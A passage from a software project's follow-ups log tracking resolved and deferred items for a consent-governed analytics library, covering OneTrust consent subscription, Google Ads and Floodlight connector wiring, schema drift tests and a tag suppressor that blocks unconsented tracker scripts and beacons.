**Deferred (047-01 craft + arch review, 2026-09-13):** the driver-level `readOnetrustActiveGroups(win)` is unit-tested, but
the `adapters/eds/index.js` glue that supplies the live `window` (`typeof window !== "undefined" ? window : undefined`) is
not integration-tested (boot tests always pass explicit `activeGroups`). Low risk (trivial glue), but the actual
production entry point is unexercised.

**Resolution trigger:** the `adapters/eds` boot gains a jsdom test that stubs `window.OnetrustActiveGroups` end-to-end
(fold into the deferred real-boot work, alongside the ad-connector boot wiring).

### Low-priority 047-01 craft nits (bundle)

**Deferred (047-01 craft review, 2026-09-13):** (a) `ERP_INTUIT_GROUP_PURPOSE_MAP` — a specific customer's config exported
from the generic `drivers/consent/onetrust.js`; documented as the reference/default map (hosts supply their own), but a
co-location smell if the reference-config set grows. (b) the source-text regex test guards (`/\bwindow\b/`, `/import/`, …)
are brittle proxies for the ambient-global-free invariant — a JSDoc example mentioning `window.OnetrustActiveGroups` would
trip them; narrow to statement-level. (c) the unused DI `read` override seam on `resolveOnetrustBootConsent` (no
caller/test) — remove if it stays unused. (d) `CONSENT_MODE_V2_PURPOSES` re-declares core's four (zero-import purity);
importing `core/consent.js`'s `CONSENT_PURPOSES` would drop the drift risk and is AC5-permitted — revisit if a third
consent-input driver arrives.

**Resolution trigger:** a second consent-input driver lands (dedupe the purpose list + the reference-map home), or the
inspector work touches these.

### 047-02 (consent-change subscription) review nits

**Deferred (surfaced by the 047-02 compliance + craft review, 2026-09-13):**
- ~~**Both-fire idempotency untested.**~~ **RESOLVED 2026-09-14 (test-hardening).** The driver subscribes BOTH
  `OneTrust.OnConsentChanged` and `OptanonWrapper` (belt-and-suspenders resilience — §A2 grounds both as functions on the
  reference site), so a single real change calls `handle.setConsent` twice. Benign today (`core/airlock.js`'s `setConsent`
  no-ops the 2nd call via its `heldBeacons.length` guard; same re-read vector, buffer already drained). Now pinned at BOTH
  levels: a driver-unit test fires both surfaces for one subscription and asserts `onChange` is called **twice** with
  identical vectors (`test/onetrust-consent-driver.test.js`, "both grounded surfaces fire for ONE change"); an integration
  test drives the double through the REAL seal and asserts `setConsent` runs twice while the held ad beacon re-maps +
  egresses **exactly once** (`test/eds-boot-onetrust.test.js`, "both grounded surfaces firing for ONE change is benign").
  A future coalesce, or a `setConsent` that reshapes unconditionally, is now a deliberate, test-visible change.
- ~~**Ad-beacon accept-flow proven synthetic-only.**~~ **RESOLVED 2026-09-14 (spec
  [048-03](specs/048-ad-connector-boot-wiring/slice-03-onetrust-composite-governance.md)).** `onetrust` is now a top-level
  `boot(config)` GOVERNANCE field: `boot()` derives the boot-time vector via `resolveOnetrustBootConsent` and, after
  `createComposite`, wires ONE `subscribeOnetrustConsentChanges({ …, onChange: (v) => composite.setConsent(v) })` call —
  fanning a change to EVERY member through the REAL `createComposite.setConsent` (no stand-in). `bootConnector` strips any
  per-connector `onetrust` from a config entry (all connector types, one chokepoint) so the composite is the SOLE
  subscriber TRUE BY CONSTRUCTION — not via the driver's first-writer-wins idempotency guard, which the frame-critique
  (2026-09-14) found CANNOT express precedence (sub-boots run before `createComposite`, so an un-stripped per-connector
  `onetrust` would win the guard and silently strand every other connector). Proven end-to-end
  (`test/eds-boot-config-onetrust.test.js`): a config booting BOTH `google-ads` AND `floodlight` under a denied OneTrust
  surface holds a beacon from each; a fixture accept flushes BOTH through the real composite (fetch fires once each,
  onDiagnostic records `flushed` for each); a later revoke holds new beacons without un-sending the already-flushed ones.
  The precedence claim itself is mutation-proven (removing the strip re-strands the ad beacon, red). **No longer proven
  against a stand-in `createAirlock` — this was the primary follow-up, now CLOSED.**
- ~~**Two weak tests.**~~ **RESOLVED 2026-09-14 (test-hardening).** (a) the over-claiming test name (`"calls ONLY onChange …
  nothing else observable"` — body only counted `onChange`) is now a real assertion: on a fire, exactly one injected-`read`
  re-read, one `onChange(vector)` with the 047-01-mapped vector, and NO re-register / NO re-wrap
  (`test/onetrust-consent-driver.test.js`, "a fire's ONLY observable effects…"). (b) the back-compat test (was
  `resolves.toBeTruthy()` only — vacuous, since a node `globalWin`-undefined subscribe is itself a no-op) now stubs a live
  `window.OneTrust` surface and asserts the `if (onetrust)` guard holds (no `OnConsentChanged` registration, no
  `OptanonWrapper` install); proven non-vacuous by a temporary guard-drop mutation that turned it red
  (`test/eds-boot-onetrust.test.js`, "the guard holds even when a live OneTrust global is present").

**Resolution trigger — DONE 2026-09-14.** 048-01 (Google Ads boot) + 048-02 (Floodlight boot) + 048-03 (the
`onetrust`-as-governance-field + composite subscription) have all landed — the trigger has now fully fired and this
section's REMAINING item (the primary follow-up, above) is CLOSED. The both-fire **coalesce decision** was revisited at
composite scale (048-03 AC4: BOTH `google-ads` and `floodlight` held, one real change fires both grounded surfaces) and
recorded as a lightweight decision, 2026-09-14 (`docs/decisions/lightweight-decisions.md`): the double-fire stays
**pinned-benign, not coalesced**, at the composite fan-out scale too — `composite.setConsent` runs twice (2×N member
`setConsent` calls), but each connector's own `heldBeacons.length` guard still makes it flush-once-per-connector
(mutation-proven: a per-connector guard regression turns the "exactly once" assertion red).

**Note on OQ13-1 (grounding correction, 2026-09-14).** Spec 048's Overview text describes 048-03 as also resolving "the
coarse-consent OQ13-1 accept-flow residual." That claim does not hold up against this file's OWN OQ13-1 definition: OQ13-1
(see the alloy "analytics-yes / personalization-no coarse consent" entry above, spec 034-01) is the `demdex`/`ad_storage`
cookie-write question for alloy's wrapped-SDK path — a live-Alloy, creds-gated residual entirely unrelated to the Google
Ads/Floodlight/OneTrust composite wiring this slice builds. 048-03 touches no alloy code and resolves no part of OQ13-1.
**OQ13-1 stays OPEN**, exactly as recorded in its own entry (unchanged by this slice) — flagged here for the
spec/reconciliation pass to correct the cross-reference in `docs/specs/048-ad-connector-boot-wiring/spec.md` (and this
slice's own Goal text), rather than silently propagating the incorrect claim into a false "RESOLVED."

### ~~Re-boot does not unsubscribe the prior composite's OneTrust subscription~~ — RESOLVED 2026-09-14 ([ADR-0028](decisions/adr-0028-onetrust-unsubscribe-reboot-safety.md))

**RESOLVED 2026-09-14 ([ADR-0028](decisions/adr-0028-onetrust-unsubscribe-reboot-safety.md)).** `subscribeOnetrustConsentChanges`
now returns an idempotent, re-boot-safe `unsubscribe()`: each grounded surface is wired ONCE as a stable trampoline over a
mutable active-handler slot, a (re-)subscription SWAPS the slot to its own handler, and `unsubscribe()` is a COMPARE-AND-CLEAR
(clears the slot only while it still holds THIS subscription's handler). The adapter folds that unsubscribe into `dispose()`
(both `bootGa4Core`'s per-connector handle and `boot(config)`'s composite), which a re-boot already calls on the prior
instance — so a re-`boot()`'s NEW subscription takes the surface over and the prior teardown (running last, via
`installOnWindow`) cannot strand it. Proven end-to-end: a re-boot's live composite still flushes its held beacon on a OneTrust
accept (`test/eds-boot-config-onetrust.test.js`), mutation-verified (reverting to the permanent-no-op guard re-strands it,
red), plus driver-unit coverage of the compare-and-clear + idempotent/null-safe unsubscribe (`test/onetrust-consent-driver.test.js`).
Original deferral note (pre-fix, retained for history):

~~**New residual named at 048-03 (non-blocking, logged not fixed) — a re-`boot(config)` does not unsubscribe the prior
composite's OneTrust subscription.**~~ `drivers/consent/onetrust.js`'s `subscribeOnetrustConsentChanges` has no unsubscribe
primitive — its only guard is a PERMANENT idempotency marker set on the passed-in `win`/`onetrust` objects (first-writer-
wins). So a second `boot(config)` call (a re-boot): `installOnWindow` disposes the prior composite's connectors
(terminates their Workers), but the prior composite's `subscribeOnetrustConsentChanges` registration on the ambient
`window`/`window.OneTrust` is never torn down, and the guard markers it set stay tripped — so the SECOND composite's own
subscription attempt silently no-ops (same object identity), and the LIVE (second) composite's ad connectors never
receive a subsequent OneTrust change (their held beacons could strand across a re-boot). **Not a new gap 048-03
introduces** — 047-02's own per-connector `bootGa4Core` subscription carried the identical open question, never resolved;
048-03 inherits + extends it to the composite scope. Deliberately NOT fixed here (a proper fix needs
`drivers/consent/onetrust.js` — spec 047, DONE — to grow an unsubscribe/teardown return value, a driver API change beyond
this wiring-only slice's declared scope, per the frame-critique's "don't force a big change" guidance).
**Resolution trigger:** a real multi-boot / SPA-style re-init scenario surfaces this in practice, or `drivers/consent/
onetrust.js` is revisited to add an unsubscribe/teardown primitive. _(Trigger fired — resolved 2026-09-14, see the RESOLVED note above.)_

## Spec 048-01 (Google Ads boot wiring) follow-ups

### ~~`contracts/instrumentation-config.schema.json` does not yet enumerate `{type:"google-ads"}`~~ — RESOLVED 2026-09-14

**Deferred (048-01, 2026-09-14):** the hand-rolled runtime validator (`adapters/eds/index.js`'s `validateConnectorEntry`)
now accepts a well-formed `{type:"google-ads", conversionId}` entry (`KNOWN_CONNECTOR_TYPES` + the required-`conversionId`
check), mirroring `ga4-gtag`'s own `measurementId` check — but the PINNED JSON Schema reference
(`contracts/instrumentation-config.schema.json`, whose discriminated union today enumerates only `ga4`/`ga4-gtag`/`pixel`/
`helix-rum`/`alloy`) was NOT updated in this slice (out of its declared file scope). `test/instrumentation-config-contract.test.js`
does not cross-check the runtime `KNOWN_CONNECTOR_TYPES` against the schema's `oneOf`, so this drift is not currently
caught by any test.

**Resolution trigger:** the next slice touching `contracts/instrumentation-config.schema.json` (likely 048-02, which adds
`{type:"floodlight"}` and would otherwise widen the SAME drift) — add both new connector types to the schema's
discriminated union in one pass, and consider a cross-check test (`KNOWN_CONNECTOR_TYPES` vs the schema's enumerated
`type` consts) so a future connector addition cannot silently drift one without the other.

**RESOLVED (048-01 fix round, 2026-09-14 — an arch-review blocker, not the resolution trigger above):** a
`googleAdsConnector` `$def` (mirroring `ga4GtagConnector`'s shape: `type`/`conversionId` REQUIRED, `consentDefault`/
`endpoint`/`ctx` optional) is added to `contracts/instrumentation-config.schema.json` and wired into the `connector`
`oneOf`, so the schema now ACCEPTS the same well-formed `{type:"google-ads", conversionId}` entry the runtime validator
already did (`test/instrumentation-config-contract.test.js`'s new "048-01 AC3" describe block). The cross-check this
entry originally only "considered" is now BUILT: a new "048-01 CROSS-CHECK" test asserts the runtime
`KNOWN_CONNECTOR_TYPES` set (read off the "unknown connector type ... expected one of: ..." error, since the const isn't
exported) equals the schema's enumerated connector `type` consts — shown red against the pre-fix schema (missing
`google-ads`), so this exact drift shape cannot silently recur for 048-02 (floodlight) or any later connector.

### ~~The manifest `purposes`/`endpoints` mirror-drift residual — applies to google-ads too~~ — RESOLVED 2026-09-14

**RESOLVED 2026-09-14 (structural SOT refactor — see the `*_MANIFEST_EVENTS` single-source-of-truth entry above).**
google-ads' `events`/`egressPurposes` are now the exported `GOOGLE_ADS_EVENTS`/`GOOGLE_ADS_EGRESS_PURPOSES`
(`connectors/google-ads/connector.js`), the SAME frozen reference the manifest declares AND `adapters/eds/index.js`
imports — the adapter mirror consts are deleted. (The `endpoints` half was never a hand-mirror: the endpoint URL
`GOOGLE_ADS_CCM_COLLECT_ENDPOINT` was already imported.) Original note (pre-fix):

~~**Noted (048-01, 2026-09-14):**~~ `GOOGLE_ADS_EGRESS_PURPOSES` (`["ad_storage"]`) and `GOOGLE_ADS_MANIFEST_EVENTS`
(`["page_view"]`) in `adapters/eds/index.js` are hardcoded consts kept in sync BY HAND with
`connectors/google-ads/connector.js`'s own `manifest.purposes.egress` / `manifest.events` — the SAME standing pattern
`GA4_EGRESS_PURPOSES`/`GA4_GTAG_MANIFEST_EVENTS`/`HELIX_RUM_MANIFEST_EVENTS` already accept (no connector's manifest is
read programmatically at boot time). Not a new residual this slice introduces, and not silently widened — flagged here
only so it isn't lost when this file's OTHER per-spec sections get reconciled.

**Resolution trigger:** unchanged from the standing pattern — if a future slice makes `bootConnector` derive `events`/
`egressPurposes` from each connector's OWN manifest object (a structural fix), google-ads' consts are removed in the same
pass as every other connector's.

### ~~AC5 rig proves the GRANTED steady-state path only — held→remap→flush stays FakeWorker-proven~~ — RESOLVED 2026-09-14

**RESOLVED 2026-09-14 (live real-chamber hold→flush rig).** A new sibling rig `rig/google-ads-hold-flush.mjs` (+
`rig/google-ads-hold-flush-harness.html`, `npm run rig:google-ads-hold-flush`, GATING in `.github/workflows/ci.yml`'s
browser-oracle job) boots the REAL adapter (`boot({ connectors:[{type:"google-ads"}], consent:{ad_storage:denied} })`,
holdOnDenied) and drives a denied→granted transition through the ACTUAL `core/airlock.js` seal AND the ACTUAL, BUILT
`google-ads-chamber.worker.js` (a genuine browser Worker). It asserts: ZERO egress while held (the real seal buffered the
denied beacon), then EXACTLY ONE flushed beacon on a mid-session `setConsent(granted)` carrying the GRANTED Consent-Mode
encoding (`gcs=G111`) — proving `createGoogleAdsRemap` RE-MAPPED under the now-current consent, not re-sent the stale
denied-era payload. Phase transitions are driven deterministically by the seal's `held`/`flushed` onDiagnostic records
(no fixed delay). PASS. Original deferral note (pre-fix): the granted steady-state was real-chamber-proven but the
held→remap→flush combination was FakeWorker-proven (`test/eds-boot-google-ads.test.js`, `test/google-ads-seal.test.js`) +
source-inspected (`core/connector-host.js` preserves `event`; `core/airlock.js` buffers `r.event` for re-map).

**Resolution trigger:** extend `rig/google-ads-chamber.mjs` (or a sibling rig) to drive a denied-then-granted consent
transition against the same real chamber. _(Trigger fired — resolved 2026-09-14 via the `rig/google-ads-hold-flush.mjs`
sibling; the FakeWorker unit tests stay as the fast hermetic guard, the rig as the real-chamber witness.)_

## Spec 048-02 (Floodlight boot wiring) follow-ups

### `core/airlock.js`'s three per-connector structures: rule-of-three extraction ASSESSED, DEFERRED (not forced)

**Assessed and declined (048-02, 2026-09-14):** floodlight is the 3rd GET-family `connector:` branch added to
`core/airlock.js` (after ga4-gtag/041-01 and google-ads/048-01), which per the repo's extract-on-third-caller convention
(ADR-0002) is the trigger to consider collapsing the three parallel per-connector structures (the `requestMapper`
ternary, the Worker-URL selection ternary, the init-message construction) into a single connector→config lookup table
routing ALL SIX connectors (ga4-gtag/pixel/dom/helix-rum/google-ads/floodlight) through it. This was seriously assessed,
not skipped — and DECLINED for this slice, for two independent, load-bearing reasons found during the assessment:

1. **The Worker-URL selection is structurally NOT a free choice.** `build.mjs`'s bundle-layout assertion regex-scans the
   ESBUILD OUTPUT for literal `new Worker(new URL("...", import.meta.url))` call sites (`build.mjs`'s
   `referencedSpecifiers` scan) — a runtime-computed specifier (`new URL(map[connector], import.meta.url)`) would still
   work in a real browser, but the build's static-literal-scan would find ZERO matches and fail the build outright
   ("no `new Worker(new URL(...))` reference found ... esbuild rewrote the worker away from the sibling-file layout").
   `core/airlock.js`'s own standing comment already names this explicitly (the connector-selection seam's header). A
   table-of-factory-functions (each entry's `worker()` method still performing its OWN literal call) would technically
   satisfy the build scan, but adds a layer of indirection whose only purpose is satisfying this one constraint — not a
   clean generalization.
2. **The three structures are NOT uniform across all six connectors — three separate special cases, not one.**
   Unifying "all connectors" would need to fold in: **helix-rum**, which supplies a `mapper:` key (POST-shaped, RUM
   sampling-bound) to `createCriticalDispatcher` — a DIFFERENT key from `requestMapper` entirely, not a variant of it;
   **pixel**, whose `requestMapper` is not a plain `createXConnector(config).handle` reference but a WRAPPING closure
   over a separately-constructed, advancedMatching-STRIPPED `pixelUnloadConnector` plus a per-call `mergeAdvancedMatching`
   merge from the `identityCache` closure variable; **dom**, which supplies NEITHER `requestMapper` NOR `mapper` at all
   (core/airlock.js's own standing comment: "INVARIANT for a FUTURE worker-mapped connector: it MUST supply the critical
   dispatcher a POST `mapper` ... or a GET `requestMapper` ... or its unload tail will silently mis-map" — dom is the
   documented exception to that invariant, not an instance of it); and now **floodlight itself**, whose init message is
   NESTED (`{type:"init", connectorConfig}`) rather than spread — the one wire-shape floodlight does NOT mirror from
   google-ads/gtag, forced by the `type`-field collision (see the slice's own deviation notes). A table unifying six
   entries with four independent special-case dimensions layered on top of the Worker-URL constraint above would
   reproduce the branching logic as per-entry escape-hatch flags rather than removing it — the "too non-uniform to unify
   without contortion" case the extraction guidance itself names as the reason to keep branches parallel.

Floodlight's branch was therefore added the SAME way ga4-gtag→google-ads was (048-01) — one more literal branch in each
of the three existing parallel structures, not a new mechanism.

**Resolution trigger:** revisit if a FUTURE connector needs a fourth GET-family branch AND at least one of the three
existing special cases (helix-rum's `mapper`, pixel's wrapping, dom's absence) has since been normalized away — at that
point the remaining heterogeneity may be small enough for a table to be a net simplification rather than a
reproduction of the branching in table form. Until then, keep growing the three parallel structures one literal branch
at a time (the established, low-risk pattern two prior slices already used successfully).

### Floodlight validator footgun — `activityType`/`cat` without `src` is silently accepted (no activity beacon)
**Logged (048-02 craft review, 2026-09-14):** `validateConnectorEntry`'s floodlight case requires only `conversionId`; an
entry that sets `activityType`/`cat` but omits `src` is accepted, then silently emits NO activity beacon (the connector
gates the whole activity form on `src` via `hasActivityIdentity`). Consistent with the connector's own permissive gate and
not required by any 048-02 AC, so left as-is — but a loud "activityType/cat set without src → activity beacon will not fire"
validation warning would close the config footgun. Small, non-blocking; do it when the floodlight boot config is next touched.

### ~~The manifest `purposes`/`endpoints` mirror-drift residual — applies to floodlight too~~ — RESOLVED 2026-09-14

**RESOLVED 2026-09-14 (structural SOT refactor — see the `*_MANIFEST_EVENTS` single-source-of-truth entry above).**
floodlight's `events`/`egressPurposes` are now the exported `FLOODLIGHT_EVENTS`/`FLOODLIGHT_EGRESS_PURPOSES`
(`connectors/floodlight/connector.js`), the SAME frozen reference the manifest declares AND the adapter imports; the
adapter mirror consts are deleted (guarded by `test/connector-manifest-vocab-sot.test.js`). Original note (pre-fix):

~~**Noted (048-02, 2026-09-14):**~~ `FLOODLIGHT_EGRESS_PURPOSES` (`["ad_storage"]`) and `FLOODLIGHT_MANIFEST_EVENTS`
(`["page_view"]`) in `adapters/eds/index.js` are hardcoded consts kept in sync BY HAND with
`connectors/floodlight/connector.js`'s own `manifest.purposes.egress` / `manifest.events` — the SAME standing pattern
`GOOGLE_ADS_EGRESS_PURPOSES`/`GOOGLE_ADS_MANIFEST_EVENTS`/`GA4_GTAG_MANIFEST_EVENTS`/`HELIX_RUM_MANIFEST_EVENTS` already
accept. Not a new residual, not silently widened — flagged for the same reconciliation-sweep reason 048-01 flagged its
own instance. Resolution trigger unchanged: the standing "derive events/egressPurposes from each connector's own
manifest" structural fix, if it ever lands, removes floodlight's consts in the same pass as every other connector's.

### ~~AC5 rig proves the GRANTED steady-state path (both DC forms) only — held→remap→flush stays FakeWorker-proven~~ — RESOLVED 2026-09-14

**RESOLVED 2026-09-14 (live real-chamber hold→flush rig — the Floodlight mirror of 048-01's).** A new sibling rig
`rig/floodlight-hold-flush.mjs` (+ `rig/floodlight-hold-flush-harness.html`, `npm run rig:floodlight-hold-flush`, GATING in
CI's browser-oracle job) boots the REAL adapter (`boot({ connectors:[{type:"floodlight"}], consent:{ad_storage:denied} })`,
no activity `src` → the single `ccm/collect` DC form) and drives a denied→granted transition through the ACTUAL
`core/airlock.js` seal AND the ACTUAL, BUILT `floodlight-chamber.worker.js`: ZERO egress while held, then EXACTLY ONE
flushed beacon on `setConsent(granted)` carrying `gcs=G111` (`createFloodlightRemap` re-mapped under the now-current
consent). PASS. Original deferral note (pre-fix): the granted steady-state (both DC forms) was real-chamber-proven but the
held→remap→flush combination was FakeWorker-proven (`test/eds-boot-floodlight.test.js`, `test/floodlight-seal.test.js`) +
source-inspected.

**Resolution trigger:** extend `rig/floodlight-chamber.mjs` to drive a denied-then-granted consent transition against the
same real chamber. _(Trigger fired — resolved 2026-09-14 via the `rig/floodlight-hold-flush.mjs` sibling. The activity-form
`remapKey` fan-out held→flush stays FakeWorker-proven — `test/floodlight-seal.test.js` — as the ccm/collect DC form is the
representative real-chamber witness here; extend the rig with an activity `src` if that second key later needs a live witness.)_

## Spec 048-03 (OneTrust composite governance) follow-ups

### ~~Pinned schema does not yet enumerate `config.onetrust`~~ — RESOLVED 2026-09-14 (048-03 fix round)

**RESOLVED 2026-09-14 (048-03 arch-blocker fix round).** The arch pass ruled this schema-lags-runtime gap a `[blocker]`
(same class as 048-01), so it was fixed in-slice, not deferred: `contracts/instrumentation-config.schema.json` now declares
a top-level `onetrust` property + `$defs/onetrustConfig` (`groupPurposeMap` required, `activeGroups?` optional; the
`win`/`onetrust` DI seams intentionally unpinned — non-serializable test-only seams) + a top-level governance-field drift
cross-check (`test/instrumentation-config-contract.test.js`). A valid `{connectors, onetrust:{groupPurposeMap}}` now passes
ajv; a malformed one is rejected; `validateConfig` also shape-checks `onetrust`. Original deferral note (pre-fix, retained
for history):

~~**Logged (048-03, 2026-09-14, NOT fixed this slice):**~~ `contracts/instrumentation-config.schema.json`'s top-level object
is `"additionalProperties": false` and does not declare an `onetrust` property, so a config exercising the new
`boot(config)` governance field (`{ connectors: […], onetrust: { groupPurposeMap } }`) would FAIL ajv validation against
the pinned schema even though the runtime happily boots it — inverting the "schema is the fuller pinned reference, the
hand-rolled validator is a documented subset" invariant `validateConnectorEntry`'s own doc comment states, the same shape
048-01's fix round closed for the `google-ads` connector `type`. Deliberately NOT fixed here: none of 048-03's 5 ACs
touch the schema/contracts surface, and the existing `test/instrumentation-config-contract.test.js` suite (which owns
schema fixtures + the `KNOWN_CONNECTOR_TYPES`↔schema cross-check) stays green either way — no test exercises `onetrust`
against the pinned schema, so the gap is silent, not test-visible, until someone writes that fixture. Scoped out to keep
this wiring-only slice's diff tight (per its own framing: "This is wiring in `boot(config)`… NO new chamber/worker/build
entry").

**Resolution trigger:** a "fix round" pass (mirroring 048-01's own) adds an `onetrust` property to the schema's top-level
`properties` (a `groupPurposeMap`/`activeGroups`/`onetrust`/`win` object shape) — or a config-surface freeze/reconciliation
pass touches `contracts/instrumentation-config.schema.json` for another reason and picks this up in the same pass.
_(Trigger fired — resolved 2026-09-14, see the RESOLVED note above.)_

### ~~The 048-03 top-level governance-field cross-check is ONE-SIDED (hand-maintained list, not runtime-derived)~~ — RESOLVED 2026-09-14

**RESOLVED 2026-09-14.** The cross-check is now TWO-SIDED. `adapters/eds/index.js` owns a `BOOT_CONFIG_TOP_LEVEL_FIELDS`
const (the closed set `boot()`/`validateConfig` read off `config`), and `validateConfig` REJECTS any unknown top-level key
loud + actionable, SURFACING that set in the error (`unknown config field … expected one of: …`) — the exact discipline
`KNOWN_CONNECTOR_TYPES` uses, and matching the pinned schema's top-level `additionalProperties: false`. The cross-check
(`test/instrumentation-config-contract.test.js`, "048-03 CROSS-CHECK (two-sided)") now reads the runtime set BACK OFF that
error text and asserts full set-equality with the schema's top-level `properties` — so a field added to `boot()`'s destructure
+ the const but forgotten in the schema goes red, AND a schema property with no runtime field goes red (mutation-verified).
Enforcement broke no existing caller (full suite green). Original note (pre-fix, retained for history):

~~**Logged (048-03 arch review, 2026-09-14):**~~ the new drift guard added by the 048-03 fix round
(`test/instrumentation-config-contract.test.js`) pins the schema's top-level `properties` against a **hand-maintained**
`BOOT_CONFIG_TOP_LEVEL_FIELDS` list, not against the runtime's own enumeration of the fields `boot()` reads. So a field
added to `boot()`'s config destructure but omitted from that list would NOT self-detect — strictly weaker than the
connector-type cross-check (048-01), which derives its set from the runtime's own `KNOWN_CONNECTOR_TYPES` error text.
Disclosed in-comment; non-blocking (the arch pass passed). **Resolution trigger:** export the top-level config-field set
from `adapters/eds/index.js` (as `KNOWN_CONNECTOR_TYPES` is effectively surfaced) so the cross-check becomes two-sided —
do it when the config surface is next touched, or a schema-freeze pass lands. _(Trigger fired — resolved 2026-09-14, see the
RESOLVED note above.)_

## Spec 049-01 (Native-tag suppressor) follow-ups

### A `<script>` arriving inside a DocumentFragment is not walked (only the direct inserted node is checked)
**Deferred:** `installTagSuppressor`'s patched `appendChild`/`insertBefore`/`replaceChild`/`append`/`prepend`/
`insertAdjacentElement` each check the DIRECT inserted node for a `<script>` match. A container that batches several
nodes into a `DocumentFragment` and inserts the FRAGMENT itself (not each `<script>` individually) would sail through
unwalked — the fragment is not itself a `<script>`, so `evaluateCandidate` returns `null` for it, and its descendants
are never independently checked. Not observed in the reference adopter (A1: `intuit-erp`'s `loadScriptOnce` creates and
inserts one `<script>` element at a time via `document.createElement('script')` + a direct DOM insertion call — no
fragment batching), so left uncovered rather than adding untested speculative surface this slice's ACs do not require.
**Resolution trigger:** if a 050 trial (or a future adopter) observes a fragment-batched script injection, extend
`evaluateCandidate` to walk a `DocumentFragment` argument's `querySelectorAll('script')` descendants (same matcher
logic, applied per descendant) — or, if that mechanism turns out to be genuinely uncoverable page-side, treat it as
the [ADR-0030](decisions/adr-0030-native-tag-suppressor.md) kill criterion (profile-side fallback) for that vendor.

### `installTagSuppressor` is single-instance (module-level state), by design — not yet a documented adopter-facing constraint
**Deferred:** the active `suppress`/`allow`/`onDiagnostic` config lives in ONE shared module-level `state` object, and
the DOM patch is applied at most once per loaded copy of the module (a marker on the wrapped prototype method — see the
module's own "IDEMPOTENT, SINGLE-INSTANCE INSTALL" docstring section). A second `installTagSuppressor(...)` call
UPDATES the active config rather than layering a second, independent patch. This is the right shape for the one
documented use case (one adopter page, one config, installed once before the container loads) and is what
`rig/tag-suppressor.mjs` proves — but it means a caller wanting two INDEPENDENT, concurrently-active matcher sets
(rather than sequential install/uninstall phases) cannot do so. No AC in 049-01/049-02 asks for concurrent independent
instances, so this was not built; flagged here so a future consumer doesn't discover the limitation only by tripping it.
**Resolution trigger:** if a real adopter (the `intuit-erp` trial, ADR-0029, or a later generic adopter) needs two
independent suppressor configs live at once, revisit the single shared `state` — e.g. return a per-install token the
patched methods dispatch on, or accept multiple registered configs and evaluate each in turn.

## Spec 049-02 (direct-beacon-transport suppression) follow-ups

### A-residual — beacon escape vectors beyond the four patched transports are scoped, not covered
**Deferred:** `installTagSuppressor`'s beacon-transport patch covers exactly four surfaces (`<img>`
src/setAttribute/srcset, `navigator.sendBeacon`, `XMLHttpRequest`, `window.fetch`) — the transports `core/egress.js`'s
`fetchInit` grounding + the reference adopter's own beacon idioms cover. A container beacon sent via WebSocket/
EventSource, `<iframe src>`/`<object>`, a CSS `url()` (e.g. a `background-image` pointed at a tracking pixel), a
`<link rel=prefetch|dns-prefetch>`, or from inside a Worker (which has its own `fetch`/`XMLHttpRequest` globals this
main-thread patch never reaches) escapes all four patched transports entirely — the same
[ADR-0030](decisions/adr-0030-native-tag-suppressor.md) kill-criterion class 049-01's own DocumentFragment/Worker/
`import()` residual already names. Not observed in the reference adopter (the grounded beacon idioms are `<img>`/
`sendBeacon`/`fetch`, per spec 049-02's own `A-transport`/`A-collision` assumptions), so left uncovered rather than
adding untested speculative surface.
**Resolution trigger:** if a 050 trial (or a future adopter) observes a beacon fired via one of these escape vectors,
extend `installTagSuppressor` with the matching interception seam (e.g. `WebSocket`'s constructor for a
tracking-only-socket case), or — if the vector is genuinely uncoverable page-side (a Worker-internal beacon, which
this main-thread module structurally cannot reach) — treat it as the ADR-0030 kill criterion (profile-side fallback)
for that vendor.

### A-residual — a container beacon sent via `fetch({keepalive:true})` at an airlock-reproduced URL is indistinguishable from airlock's own, and is NOT suppressed
**Deferred:** the transport-of-emission carve-out (spec 049-02 AC2) exempts EVERY `fetch` call whose `init.keepalive
=== true`, unconditionally — it cannot further ask "but is THIS keepalive-fetch call actually the container's, not
airlock's?" because both are byte-identical in shape (same transport, same signature) at the SAME url. So a
hypothetical container template that fires its OWN beacon via `fetch(url, {keepalive:true})` (rather than the grounded
`<img>`/`sendBeacon` idioms) at a URL an airlock-migrated vendor also reproduces would NOT be suppressed — it reads as
airlock's own egress. This fails toward the SAFE direction (never dropping airlock's own data, never a false parity
failure from over-suppression) but does mean a generic adopter with this specific container behavior would see a
double-emission (both the container's copy and airlock's survive) rather than airlock being the sole emitter.
**Cannot bite the actual MVP9 trial:** all four trial vendors are runtime-based (their beacons are runtime-*emitted*,
already fully killed by 049-01 — no runtime, no beacon), never a runtime-less direct keepalive-fetch beacon; this
residual only concerns a hypothetical generic bare-pixel adopter whose container itself calls `fetch(...,
{keepalive:true})` — none exists on the reference site (`martech.golden.json`'s beacons are gtag/fbevents-runtime
emitted, not direct fetch calls).
**Resolution trigger:** if a real adopter's container is observed firing beacons via `fetch({keepalive:true})`
directly (bypassing `<img>`/`sendBeacon`), the URL-based `allow`/`suppress` distinction alone cannot resolve the
collision — a further discriminator (e.g. a page-load-order heartbeat, or requiring the adopter to route its own
beacon through a distinguishable wrapper) would need its own spec/ADR; until then this is the honest limit of the
transport-of-emission carve-out, named per ADR-0030's kill-criterion discipline, not hidden.

### Reconciliation residual (arch/compliance review, 049-02) — a suppressed `XMLHttpRequest` does not simulate completion, unlike `sendBeacon`/`fetch`
**Deferred:** the suppressed `sendBeacon` patch returns `true` and the suppressed `fetch` patch resolves a synthetic
`204`, both DELIBERATELY so the caller sees success and is not nudged toward a fallback on a DIFFERENT transport (the
"don't leak a failure signal" rationale in the module's beacon-suppression comments). The suppressed `XMLHttpRequest`
`send`, by contrast, simply returns without firing any completion event — so container code chained on
`xhr.onload`/`onloadend` would stall rather than proceed. Low severity, NOT built out: XHR is a defensive surface (the
reference adopter's grounded idioms are `<img>`/`sendBeacon`/`fetch`, never XHR), the effect fails toward
not-loading-the-tracker (the safe direction), and because all four transports are suppressed for a matching URL, a
timeout-driven fallback from a stalled XHR lands on another already-suppressed transport anyway (only the
already-logged non-four escape vectors would leak). Flagged for consistency, not correctness (compliance re-review,
2026-09-15).
**Resolution trigger:** if a real adopter's container fires a matching beacon via `XMLHttpRequest` AND chains
page/consent logic on its completion events (so a silent stall is observable), extend the suppressed `send` to
simulate a successful completion (a `readystatechange` → `DONE` with a 2xx status + `load`/`loadend`), mirroring the
`sendBeacon`/`fetch` simulate-success discipline; add the matching rig assertion.

### Reconciliation residual (arch review, 049-02) — two concurrently-loaded module copies interact on install/uninstall
**Deferred:** extends the single-shared-`state` limitation above. If TWO copies of `tag-suppressor.js` are loaded and
both call `installTagSuppressor`, the second copy's `patchMethod` no-ops against the FIRST copy's prototype marker (so
